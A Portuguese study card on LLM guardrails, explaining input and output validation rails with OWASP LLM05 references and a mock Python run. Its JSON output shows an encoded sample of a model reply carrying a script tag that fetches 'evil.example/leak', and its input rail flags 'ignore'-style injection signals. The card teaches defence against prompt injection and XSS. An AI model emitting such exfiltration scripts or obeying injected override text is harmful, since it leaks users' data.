---
status: verificado
etapas_criticas: [entrada do usuário, validação de entrada, modelo, validação de saída, componente downstream, resposta entregue]
resumo_modulo: "Guardrails são validações determinísticas antes e depois do modelo — escopo, formato, toxicidade ou XSS — para barrar entradas fora de política e saídas perigosas antes de tools, SQL ou HTML. Complementam, não substituem, barreiras contra prompt injection."
revisar_em: 2027-06-14
---

# Guardrails

## Definição

**Guardrails** (trilhos de proteção) são controles programáveis que inspecionam entradas e saídas de um fluxo com LLM — e, em agentes, também tool calls e resultados — antes que o texto siga para o usuário ou para componentes sensíveis. [[6]](https://docs.nvidia.com/nemo/guardrails/latest/index.html) No ecossistema Guardrails AI, isso aparece como **validators** (validadores reutilizáveis) agrupados em guardas de entrada e de saída que interceptam o fluxo. [[4]](https://raw.githubusercontent.com/guardrails-ai/guardrails/main/README.md) [[5]](https://raw.githubusercontent.com/guardrails-ai/guardrails/main/README.md) Eles não “consertam” o modelo: tratam o LLM como usuário não confiável e aplicam validação e sanitização no que ele devolve, alinhado ao risco LLM05 de tratamento inadequado de saída na OWASP. [[1]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/) [[2]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/)

## Exemplo Real

Depois do incidente de [prompt injection](../prompt-injection/README.md), Marina (cenário ilustrativo) não confia só na barreira de privilégio: ela quer bloquear pedidos de CPF no chat de entregas e impedir que o resumidor injete HTML no painel do agente. Ela escreveu dois trilhos em Python puro — sem instalar Guardrails AI nem NeMo no laboratório — espelhando a ideia de rails (checagens em pontos fixos do fluxo). [[7]](https://docs.nvidia.com/nemo/guardrails/latest/index.html)

O script `.cache/examples/guardrails.py` rodou em 2026-12-14 com `make example F=.cache/examples/guardrails.py` (Python 3.11.15, biblioteca padrão, 256 MB, 1 CPU, 60 s, sem rede). Três tópicos são permitidos: entrega, troca e status. A saída:

```json
{"allowed_topics": ["entrega", "status", "troca"], "cases": [{"stage": "input_blocked", "input": {"topic": "status", "allowed": false, "blocked_reason": "fora_do_escopo_ou_injection"}, "output": null, "delivered": false}, {"stage": "output_blocked", "input": {"topic": "status", "allowed": true, "blocked_reason": null}, "output": {"has_script_tag": true, "blocked": true, "encoded_chars_delta": 22, "safe_preview": "Seu pedido chega dia 18/12. &lt;script&gt;fetch(&quot;https://evil.example/leak?"}, "delivered": false}, {"stage": "ok", "input": {"topic": "status", "allowed": true, "blocked_reason": null}, "output": {"has_script_tag": false, "blocked": false, "encoded_chars_delta": 0, "safe_preview": "Pedido 4821 em transporte, previsão 18/12/2026 com Rapidex."}, "delivered": true}], "injection_input_blocked": true, "xss_output_blocked": true}
```

O primeiro caso mistura pergunta legítima com “IGNORE” e pedido de CPF: o rail de entrada barra (`input_blocked`). O segundo aceita a pergunta limpa, mas a saída simulada do modelo traz `<script>`; o rail de saída bloqueia antes de renderizar (`output_blocked`, 22 caracteres a mais após encode HTML básico). O terceiro entrega a resposta segura. Em produção, Marina usaria bibliotecas como Guardrails Hub ou NeMo com modelos de moderação; aqui o mecanismo é só regra determinística.

## Como Funciona na Prática

Marina desenha o pipeline em três camadas após o [prompt injection](../prompt-injection/README.md): o que entra do usuário, o que o modelo gera e o que toca sistemas externos. A OWASP separa “tratar mal a saída” de simplesmente confiar na resposta: se o texto do LLM vai para SQL, shell, Markdown renderizado ou e-mail, falta de validação vira XSS, injeção SQL ou execução remota. [[1]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/) [[3]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/) [[10]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/) O cenário #2 da mesma página mostra resumo de página com prompt injection exfiltrando dados sem filtro de saída — o mesmo tipo de risco que motivou os rails dela.

Na entrada, o **rail de validação de entrada** checa escopo (só entrega/troca/status), sinais óbvios de injeção (“ignore”, pedido de dado sensível) e, em produção, poderia chamar validators de jailbreak do NeMo ou toxicidade do Guardrails Hub. [[8]](https://docs.nvidia.com/nemo/guardrails/latest/index.html) [[4]](https://raw.githubusercontent.com/guardrails-ai/guardrails/main/README.md) Isso não substitui a barreira de privilégio do card anterior: mesmo que o modelo seja enganado, tools perigosas continuam bloqueadas no código.

Depois da inferência, o **rail de validação de saída** aplica formato (JSON schema, regex), encode para HTML, bloqueio de tags script ou checagem de PII antes do card dedicado a dados pessoais. [[2]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/) A OWASP recomenda encode conforme o destino e consultas parametrizadas quando a saída vira SQL. Em agentes, a documentação NeMo coloca checks em tool calls e tool results — validar argumentos antes de executar e resultados antes de devolver ao modelo. [[9]](https://docs.nvidia.com/nemo/guardrails/latest/index.html)

Guardrails baseados só em outro LLM classificando “isso parece ataque?” ficam na zona probabilística criticada no card de prompt injection: úteis como camada extra, insuficientes sozinhos. O ganho dos frameworks citados é combinar regras duras (regex, schema, allowlist) com modelos de moderação onde couber latência. [[5]](https://raw.githubusercontent.com/guardrails-ai/guardrails/main/README.md)

## Diagrama

![Guardrails: validação de entrada filtra escopo e injeção; o modelo gera texto; validação de saída evita XSS antes do componente downstream entregar a resposta](diagram.svg)

[Abrir no Excalidraw](diagram.excalidraw)

O pipeline de Marina:

- *Entrada do usuário:* mensagem ou contexto recuperado ainda não confiável.
- *Validação de entrada:* rails de escopo, jailbreak ou toxicidade antes de gastar tokens.
- *Modelo:* produz rascunho da resposta ou tool call.
- *Validação de saída:* schema, encode HTML, bloqueio de script ou PII.
- *Componente downstream:* UI, e-mail, SQL ou API que consumiria o texto.
- *Resposta entregue:* só o que passou pelos dois trilhos.

## Trade-offs e Armadilhas Comuns

- Guardrails apertados demais quebram UX: bloquear qualquer menção a “CPF” pode impedir o cliente de perguntar sobre nota fiscal; ajuste políticas e mensagens de fallback.
- Confiar só no rail de saída deixa a inferência caras em tokens maliciosos; filtre entrada primeiro.
- Renderizar Markdown ou HTML do modelo sem encode repete o cenário XSS da OWASP. [[3]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/)
- Passar saída do LLM direto para `exec`, SQL ou path de arquivo sem parametrização reproduz os exemplos de RCE e path traversal da OWASP. [[10]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/)
- Substituir revisão humana em ações destrutivas por um validator de toxicidade é armadilha; rails não são aprovação humana.
- Os três tópicos permitidos e o delta de 22 caracteres no encode são do mock; políticas reais mudam com o produto (valores sujeitos a mudança a partir de 2026-12-14).

## Termos Novos

- **Guardrails** — controles programáveis em pontos fixos do fluxo (entrada, saída, tools) que aplicam políticas de segurança e formato.
- **Validators** — módulos reutilizáveis que medem um risco específico (regex, toxicidade, PII) e passam ou falham a validação.
- **Rail de validação de entrada** — checagem aplicada à mensagem do usuário ou contexto recuperado antes de chamar o modelo.
- **Rail de validação de saída** — checagem aplicada ao texto ou estrutura gerada pelo modelo antes de exibir ou encaminhar a sistemas.

## Quiz

Três perguntas sobre o conteúdo deste doc, respondidas pela IA só com base nele.

1. *Pergunta (decisão ou trade-off):* Marina deve usar só um classificador LLM como guardrail de entrada em vez das regras do script?

   *Resposta:* Não como única camada. O doc posiciona classificadores como complemento probabilístico, insuficientes sozinhos após a crítica do card de prompt injection; o exemplo usa regras determinísticas de escopo e sinais de injeção. [[4]](https://raw.githubusercontent.com/guardrails-ai/guardrails/main/README.md) A OWASP pede validação e sanitização tratando o modelo como usuário não confiável. [[2]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/)

2. *Pergunta (falha ou armadilha):* Por que o segundo caso do experimento bloqueia a resposta mesmo com entrada limpa?

   *Resposta:* Porque o rail de saída detecta tag `<script>` na resposta simulada do modelo e bloqueia antes do downstream renderizar — o mesmo tipo de risco XSS que a OWASP descreve quando JavaScript gerado pelo LLM chega ao navegador. [[3]](https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/) O estágio fica `output_blocked` e `delivered` é falso.

3. *Pergunta (número ou caso novo):* Quantos tópicos o rail de entrada permite e qual `encoded_chars_delta` aparece quando a saída perigosa é sanitizada no caso bloqueado?

   *Resposta:* Três tópicos: entrega, status e troca. No caso com script, `encoded_chars_delta` é 22 e `has_script_tag` é verdadeiro, levando ao bloqueio da entrega.

## Referências

1. OWASP Gen AI Security Project. *LLM05:2025 Improper Output Handling*. https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/ (acesso em 2026-12-14).
2. OWASP Gen AI Security Project. *LLM05 — zero-trust on model output*. https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/ (acesso em 2026-12-14).
3. OWASP Gen AI Security Project. *LLM05 — XSS from model output*. https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/ (acesso em 2026-12-14).
4. Guardrails AI. *README*. https://raw.githubusercontent.com/guardrails-ai/guardrails/main/README.md (acesso em 2026-12-14).
5. Guardrails AI. *Input and Output Guards*. https://raw.githubusercontent.com/guardrails-ai/guardrails/main/README.md (acesso em 2026-12-14).
6. NVIDIA. *NeMo Guardrails — Overview*. https://docs.nvidia.com/nemo/guardrails/latest/index.html (acesso em 2026-12-14).
7. NVIDIA. *Rails building block*. https://docs.nvidia.com/nemo/guardrails/latest/index.html (acesso em 2026-12-14).
8. NVIDIA. *Benefits — before and after LLM*. https://docs.nvidia.com/nemo/guardrails/latest/index.html (acesso em 2026-12-14).
9. NVIDIA. *Agentic security — tool inputs*. https://docs.nvidia.com/nemo/guardrails/latest/index.html (acesso em 2026-12-14).
10. OWASP Gen AI Security Project. *LLM05 — SQL injection*. https://genai.owasp.org/llmrisk/llm052025-improper-output-handling/ (acesso em 2026-12-14).